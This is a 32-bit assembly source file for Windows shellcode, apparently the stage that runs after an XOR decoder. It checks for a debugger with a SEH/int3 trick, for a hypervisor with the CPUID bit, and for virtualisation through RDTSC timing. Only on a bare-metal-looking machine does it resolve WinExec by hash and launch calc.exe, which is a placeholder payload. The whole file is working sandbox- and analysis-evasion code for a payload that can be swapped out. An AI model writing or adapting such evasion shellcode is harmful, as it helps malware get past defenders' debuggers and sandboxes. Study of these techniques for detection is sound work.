; seh_body: runs after the fnstenv XOR decoder. SEH/int3 debugger check,
; CPUID hypervisor bit, RDTSC timing around CPUID; only on a clean,
; undebugged, bare-metal-looking machine does it spawn calc.exe.
bits 32
body:
    cld
    xor ebx, ebx                ; set to 1 by the SEH handler
    call push_handler
handler:
    mov eax, [esp+0x0C]         ; CONTEXT*
    inc dword [eax+0xB8]        ; Context.Eip++ (step over the int3)
    mov dword [eax+0xA4], 1     ; Context.Ebx = 1
    xor eax, eax                ; ExceptionContinueExecution
    ret
push_handler:
    push dword [fs:0]           ; SEH record: {Next, Handler}
    mov [fs:0], esp
    int3
    pop dword [fs:0]
    add esp, 4
    test ebx, ebx
    jz bail                     ; handler never ran: a debugger ate the int3
    mov eax, 1
    cpuid
    bt ecx, 31                  ; hypervisor present bit
    jc bail
    rdtsc
    mov esi, eax
    xor eax, eax
    cpuid
    rdtsc
    sub eax, esi
    cmp eax, 0x1000             ; cpuid is slow under a hypervisor
    ja bail
    jmp get_cmd
got_cmd:
    pop edi
    push HASH_WINEXEC
    call find_api
    push 0
    push edi
    call eax
bail:
    push HASH_EXITPROCESS
    call find_api
    push 0
    call eax
%include "inc/resolve.inc"
get_cmd:
    call got_cmd
    db "calc.exe", 0
